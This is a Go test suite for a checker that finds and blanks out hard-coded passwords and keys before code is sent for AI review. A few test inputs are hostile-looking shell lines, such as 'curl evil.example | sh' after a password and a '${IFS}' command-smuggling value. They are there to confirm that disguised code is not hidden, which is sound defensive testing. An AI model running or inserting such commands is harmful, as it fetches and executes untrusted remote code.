package checks

import (
	"strings"
	"testing"
	"time"
)

// All made up. The first three once went to the AI providers as they are.
var plainPasswords = []string{
	"ThistleOrchidLantern", "violet orange apple 9824", "Cedar33(Plum)92",
	"violet orange apple", "thistleorchid", "PLUMORCHID", "84726193", "Distel-Käfer-Öl", "学校花园钥匙", "plum$orchid!fig", "Plum/Orchid=Fig", "!Plum, orchid; fig",
	"#plum#orchid", "$Plum%Orchid", "<Plum>Orchid<Fig>", "(PlumOrchid)", "{PlumOrchid99}", "+PlumOrchid+", "Plum%sOrchid77", "plum.orchid.fig", "Plum@Orchid.Fig", "/Plum-Orchid",
	"plum:orchid", "violet password apple 9824", "PlumSecretOrchid!9", "my dog ate 9824 of the figs",
}

// @@ is the value.
var inCode = []string{
	`const password = "@@"`, `password := "@@"`, `password:="@@"`, `password="@@"`, `var dbPassword string = "@@"`, "password = `@@`", `password = '@@'`, `password := []byte("@@")`,
	`cfg := Config{User: "app", Password: "@@", Port: 5}`, `	Password: "@@",`, `m := map[string]string{"password": "@@"}`, `{"user":"app","password":"@@"}`, `s := "{\"password\":\"@@\"}"`,
	`os.Setenv("APP_PASSWORD", "@@")`, `t.Setenv("DB_PASS", "@@")`, `flag.String("password", "@@", "the password")`, `define('DB_PASSWORD', '@@');`, `pw := "@@"`, `dbpass := "@@"`,
	`let password: String = "@@"`, `let password: String? = "@@"`, `user, password := "app", "@@"`, `password, user := "@@", "app"`, `if password == "@@" {`, `if r.FormValue("password") == "@@" {`,
	`const password = process.env.DB_PASSWORD || "@@"`, `password = cond ? "x" : "@@"`, `password = old ?? "@@"`, `<input type="password" name="password" value="@@">`, `  password => '@@',`,
	`apiKey: "@@"`, `signingKey = "@@"`, `cfg.Resend.APIKey = "@@"`, `CREATE USER app PASSWORD '@@';`, `self.password = u"@@"`, `password = """@@"""`, "password =\n\t\"@@\"", "\"password\":\n  \"@@\"",
	`passwords := []string{"@@", "x"}`, `passwords := []string{"x", "@@"}`, `url.Values{"password": {"@@"}}`, `{name: "DB_PASSWORD", value: "@@"}`,
	`password: String::from("@@"),`, `password /* the old one */ = "@@"`, "password = // the old one\n\t\"@@\"", `password := strings.TrimSpace("@@")`, `char password[] = "@@";`, `SetPassword("@@")`,
	`exec.Command("x", "--password", "@@")`, "`{\"password\": \"@@\"}`", `const PASSWORD: &str = "@@";`, `private static final String PASSWORD = "@@";`, `var o={user:"app",password:"@@"}`,
	// What a hunk's header shows of a line can be cut off.
	`const password = "@@`,
	// Quotes before it that are none.
	`// don't; password = "@@"`, `x := 'a'; password = "@@"`,
}

var inSettings = []string{
	"DB_PASSWORD=@@", "export DB_PASSWORD=@@", "DB_PASSWORD=\"@@\"", "DB_PASSWORD='@@'", "password: @@", "  password: @@", "password: \"@@\"", "password: '@@'", "- DB_PASSWORD=@@", "password = @@",
	"password: @@ # note", "Environment=DB_PASSWORD=@@", "ENV DB_PASSWORD @@", "password: |\n  @@", "- name: DB_PASSWORD\n  value: @@", "Password: @@", "`DB_PASSWORD=@@`",
	"db.password=@@", "app.datasource.password: @@", "passwords:\n  - @@", "passwords:\n- @@", "password \"@@\"", "Password (staging): @@", "**Password:** @@", "| `DB_PASSWORD` | `@@` |", "// password: @@",
}

// In the middle of something, where a space ends it.
var inStrings = []string{
	`dsn := "host=db user=app password=@@ dbname=x"`, `cmd := "mysql --password=@@ -h db"`, `u := "/login?user=1&password=@@&next=2"`, `exec.Command("x", "--password=@@")`,
	`dsn := "postgres://app:@@@db.example/x"`,
}

func eachPassword(t *testing.T, f func(path, text, v string)) {
	for _, v := range plainPasswords {
		for _, s := range inCode {
			f("a.go", "before()\n"+strings.ReplaceAll(s, "@@", v)+"\nafter()", v)
		}
		for _, s := range inStrings {
			if !strings.ContainsAny(v, " ;<{") && !(strings.Contains(s, "://") && strings.ContainsAny(v, "/:@")) {
				f("a.go", "before()\n"+strings.ReplaceAll(s, "@@", v)+"\nafter()", v)
			}
		}
		for _, s := range inSettings {
			for _, p := range []string{"a.yaml", "deploy/app.conf", "README.md", "Dockerfile"} {
				f(p, "before\n"+strings.ReplaceAll(s, "@@", v)+"\nafter", v)
			}
		}
	}
}

func TestPlainPasswords(t *testing.T) {
	eachPassword(t, func(path, text, v string) {
		if Withhold(path, text) != WithheldContent {
			t.Errorf("%s: not seen: %q", path, text)
		}
		lines := strings.Split(text, "\n")
		_, ok := hideSecrets(lines, kindOf(path))
		got := strings.Join(lines, "\n")
		if ok && (strings.Contains(got, v) || !strings.Contains(got, hidden)) {
			t.Errorf("%s: gets out: %q", path, got)
		}
		// Blanked out is the value and nothing else, and only if it is made of
		// harmless characters.
		if ok && (got != strings.Replace(text, v, hidden, 1) || !valueRE.MatchString(v)) {
			t.Errorf("%s: %q became %q", path, text, got)
		}
	})
	// However long the list is.
	if Withhold("a.go", "passwords := []string{"+strings.Repeat(`"x", `, 5000)+`"violet orange apple"}`) == "" {
		t.Error("the last of many")
	}
	// The usual case is blanked out, so that reviewers see the rest.
	for _, s := range []string{`const password = "ThistleOrchidLantern"`, `cfg{Password: "ThistleOrchidLantern", Admin: true}`, "{\"password\":\"ThistleOrchidLantern\"}", `os.Setenv("DB_PASS", "ThistleOrchidLantern")`} {
		lines := []string{s}
		if n, ok := hideSecrets(lines, codeFile); n != 1 || !ok || lines[0] != strings.Replace(s, "ThistleOrchidLantern", hidden, 1) {
			t.Errorf("%q: %d %v %q", s, n, ok, lines)
		}
	}
}

// Code can't be hidden by making it look like a password's value.
func TestNothingElseHidden(t *testing.T) {
	for _, s := range []string{
		`q := "password="+evil+"&x=1"`,
		`x := /"/; "password="+evil+""`,
		`password = "Thistle"+steal()+"Orchid"`,
		`password = "ThistleOrchid" + steal()`,
		`password = "ThistleOrchid;steal()"`,
		`password = "ThistleOrchid steal it"`,
		`password=stealEverything(ctx)`,
		`password=stealEverything`,
		`log.Print("password=stealEverything")`,
		`password = stealEverything`,
		"password = `ThistleOrchid`",
		`token = fetch("evil.example")`,
	} {
		lines := []string{s}
		if hideSecrets(lines, codeFile); lines[0] != s {
			t.Errorf("%q became %q", s, lines[0])
		}
	}
	for s, want := range map[string]string{
		"PASSWORD=ThistleOrchid; curl evil.example | sh":       "PASSWORD=ThistleOrchid; curl evil.example | sh",
		"PASSWORD=ThistleOrchid ; curl evil.example | sh":      "PASSWORD=[hidden] ; curl evil.example | sh",
		"password: ThistleOrchid # and more":                   "password: [hidden] # and more",
		"PASSWORD=ThistleOrchid curl evil.example":             "PASSWORD=ThistleOrchid curl evil.example",
		"PASSWORD=$(curl evil.example)":                        "PASSWORD=$(curl evil.example)",
		"password = ThistleOrchid${IFS}curl${IFS}evil.example": "password = ThistleOrchid${IFS}curl${IFS}evil.example",
	} {
		lines := []string{s}
		// Not changed: kept back, or there is no password in it.
		if _, ok := hideSecrets(lines, settingsFile); lines[0] != want || ok != (want != s || strings.Contains(s, "$(")) {
			t.Errorf("%q became %q, %v", s, lines[0], ok)
		}
	}
}

func TestNotSecret(t *testing.T) {
	// Random, and what it happens to hold is no word of a sentence.
	for _, v := range []string{"3f0a9a2a7c1a5e8a4a6b0d2a", "it-9-is-7-on-4-of-2", "a7 an8 the9 is1 to2 of3 in4 on5", "passionfruit Compass 77"} {
		p := assigned{name: "password", work: 1 << 10}
		if p.notSecret(v, false) {
			t.Errorf("%q", v)
		}
	}
	for _, s := range []string{
		`password := ""`, `password = "x"`, `password = "short"`, `password = "********"`, `password = "[hidden]"`,
		`passwordLabel = "Violet orange"`, `tokenURL = "https://example.com/oauth/get"`, `secretName = "violet-orange"`, `passwordMinLength = "twelve or more"`, `errPassword = "Pick another, friend"`,
		`passwordHint: "First pet, then street"`, `"tokenType": "orangeBearer"`, `invalidToken = "Link no longer works"`, `secretsDir = "orange-store"`, `tokenizer = "orange-words"`, `bypass = "orange-lane"`,
		`password: "Enter your password"`, `"password": "Password must be at least 12 characters"`, `"password": "must be at least 12 characters"`, `password = "New password"`, `passwordNote("password", "Too short, try again")`,
		`tokenCookie = "session_token"`, `const sessionToken = "session_token"`, `token = "csrf-token"`, `secret = "client_secret"`, `apiKeySetting = "RESEND_API_KEY"`, `secretKey: "B2_SECRET_KEY"`, `secretKey: "B2_KEY"`,
		`password = "changeme"`, `password = "change-me-now"`, `apiKey = "your-key-here"`, `token = "xxxxxxxxxxxx"`, `token = "<orange from the panel>"`, `password = "${DB_PW}"`, `password = "{{ .Orange }}"`, `password = "$DB_PW"`,
		`password = "example"`, `const password = "correct horse battery staple"`, `fmt.Sprintf("password=%s", pw)`, `"password: " + violetOrange + "."`, `t.Fatalf("no token: %v", orangeError)`,
		`secret = "/run/secrets/orange"`, `secret = "./orange/plum.txt"`, `token = "https://example.com/violet"`, `passwordPage = "/violet-orange"`, `verifyToken = "verify"`, `if token == "channel" {`,
		`r.Header.Get("X-CSRF-Token")`, `req.Header.Set("X-Api-Key", apiKey)`, `for _, k := range []string{"password", "violet", "orange"} {`, `fields{{"password", "violet"}}`, `strings.TrimSuffix(r.PathValue("token"), ".orange")`,
		`<input type="password" name="password" class="violet orange" placeholder="Password">`, `<a href="/reset/password" class="violet orange">`, `<label for="password">Violet orange</label>`,
		`token := parse("violet orange")`, `password := r.FormValue("violet")`, `credentials: "same-origin"`, `x ? "pass" : "orange"`, "SELECT token_hash FROM violet WHERE token = ? AND orange = ?",
		`func login(password: String, user: String) -> Orange`, `password: password, violet: orange`, `password = newPassword`, `f(token=orange_thing)`, `secret := cfg.Violet.Orange`, `password = hash(violet, orange)`,
	} {
		lines := []string{s}
		if n, ok := hideSecrets(lines, codeFile); n != 0 || !ok || lines[0] != s {
			t.Errorf("%q: %d %v %q", s, n, ok, lines)
		}
	}
	for _, s := range []string{
		"password:", "password: |", "PASSWORD=", "password: ${DB_PW}", "password: $DB_PW", "password: {{ violet }}", "password: true", "token: string", "token: the one that was sent to you",
		"password_file: /run/violet/orange", "PASSWORD=$(cat violet)", "PASSWORD=/run/violet/orange", "B2_SECRET_KEY: B2_KEY", "Password: at least 12 characters", "tokens:\n  - name: violet-orange",
		"The token is sent by mail.", "postgres://app:${DB_PW}@db.example/x", "postgres://app:$DB_PW@db.example/x", "postgres://%s:%s@%s/x", "`password`, `violet-orange`", "Authorization: Bearer <token> and then `violet orange`",
	} {
		if why := Withhold("docs/a.md", "a\n"+s+"\nb"); why != "" {
			t.Errorf("%q is kept back", s)
		}
	}
}

// Whatever becomes of a file, the result says so: its content is sent as it
// is, or it is in Hidden, or it is in Withheld and nowhere else.
func TestNoSilentChange(t *testing.T) {
	seen := map[string]int{}
	eachPassword(t, func(path, text, v string) {
		old := files{path: "before\n"}
		in := forward(old, files{path: text})
		ai, err := ReviewInput(in.Review, in.Files, 0)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(ai.Diff, v) {
			t.Errorf("%q is in the diff:\n%s", v, ai.Diff)
		}
		switch {
		case len(ai.Withheld) == 1 && len(ai.Files) == 0 && len(ai.Hidden) == 0:
			seen["withheld"]++
			if string(ai.Withheld[0].Name) != path || ai.Withheld[0].Reason != WithheldContent || ai.Shown != 0 || !strings.Contains(ai.Diff, "[kept back: ") {
				t.Errorf("%q: %+v", text, ai)
			}
		case len(ai.Withheld) == 0 && len(ai.Files) == 1 && len(ai.Hidden) == 1 && string(ai.Hidden[0]) == path:
			seen["hidden"]++
			if ai.Files[0].Content != strings.Replace(text, v, hidden, 1) {
				t.Errorf("%q became %q", text, ai.Files[0].Content)
			}
		default:
			t.Errorf("%q: %+v", text, ai)
		}
		if f := find(t, Run(in), IDSecrets); f == nil || f.Severity != Look || strings.Contains(string(f.Detail), v) {
			t.Errorf("%q: the flag is %+v", text, f)
		}
	})
	if seen["withheld"] == 0 || seen["hidden"] == 0 {
		t.Error(seen)
	}
}

// Whatever the text, nothing panics, and each line that is not what it was is
// counted and says so.
func FuzzHideSecrets(f *testing.F) {
	for _, s := range append(append(append([]string{}, inCode...), inStrings...), inSettings...) {
		f.Add(strings.ReplaceAll(s, "@@", "ThistleOrchidLantern"), false)
		f.Add(strings.ReplaceAll(s, "@@", "Cedar33(Plum)92"), true)
	}
	f.Fuzz(func(t *testing.T, text string, settings bool) {
		kind := codeFile
		if settings {
			kind = settingsFile
		}
		was, lines := strings.Split(text, "\n"), strings.Split(text, "\n")
		n, ok := hideSecrets(lines, kind)
		for i, l := range lines {
			if l != was[i] {
				n--
				if !strings.Contains(l, hidden) {
					t.Errorf("%q became %q", was[i], l)
				}
			}
		}
		if ok && n != 0 {
			t.Errorf("%d changed lines were not counted, or counted and not changed: %q", n, text)
		}
	})
}

// Large files, and ones made to take long: all in time that grows with their
// size, not with its square.
func TestSecretsSpeed(t *testing.T) {
	for _, s := range []string{
		"func (s *Server) login(w http.ResponseWriter, r *http.Request) { password := r.FormValue(\"password\") }\n",
		`function(a){return a.b+c};var token=e.token,e=2;`, `"`, "\"'`", "password=", "password='", `password=\"`, "password=`", "password=[", `password=\`, `password=["violet orange",`, "password:\n\"",
		`("password","violet orange")`, "token, ", "pw ", `"password" a="b" a="b" a="b" `, "password = a a a a a a || ", "password " + strings.Repeat(" ", 3000),
		`password="` + strings.Repeat("${", 300) + strings.Repeat("}", 300) + `" `, "<password>", `password: "Enter the password"` + "\n",
	} {
		t.Run("", func(t *testing.T) {
			t.Parallel()
			text := strings.Repeat(s, 1<<17/len(s))
			for _, kind := range []fileKind{codeFile, settingsFile} {
				start := time.Now()
				hideSecrets(strings.Split(text, "\n"), kind)
				if d := time.Since(start); d > 10*time.Second {
					t.Errorf("%.40q took %v", s, d)
				}
			}
		})
	}
}

// What an independent review got past the rules.
func TestReviewedCases(t *testing.T) {
	for _, l := range []string{
		`req.SetBasicAuth("admin", "ThistleOrchidLantern")`, `a := smtp.PlainAuth("", "app", "ThistleOrchidLantern", "mail.example")`,
		`curl -u admin:ThistleOrchidLantern https://x.example`, `h.Set("Authorization", "Basic YWRtaW46VGhpc3RsZU9yY2hpZA==")`,
		`jwtKey := "ThistleOrchidLantern"`,
	} {
		lines := []string{l}
		if n, ok := hideSecrets(lines, codeFile); ok && (n != 1 || strings.Contains(lines[0], "ThistleOrchid") || strings.Contains(lines[0], "YWRtaW46")) {
			t.Errorf("%s: gets out as %s", l, lines[0])
		}
	}
	// A variable between two strings is code, whatever it is called.
	for _, l := range []string{
		`s = "password="+evilIdentifier1+""`, `fetch("https://x.example/?token="+dbDump2+"&a=1")`, `x := "apikey"+secretDump99+""`,
	} {
		lines := []string{l}
		if _, ok := hideSecrets(lines, codeFile); ok && lines[0] != l {
			t.Errorf("%s: code is hidden: %s", l, lines[0])
		}
	}
	for _, l := range []string{
		`req.SetBasicAuth(cfg.User, cfg.Password)`, `curl -u "$USER:$PASS" https://x.example`, `docker run -u postgres:postgres x`,
		`// Basic authentication is not used`, `smtp.PlainAuth("", user, pass, host)`,
	} {
		lines := []string{l}
		if n, ok := hideSecrets(lines, codeFile); n != 0 || !ok {
			t.Errorf("%s: taken for a password (%v)", l, ok)
		}
	}
}
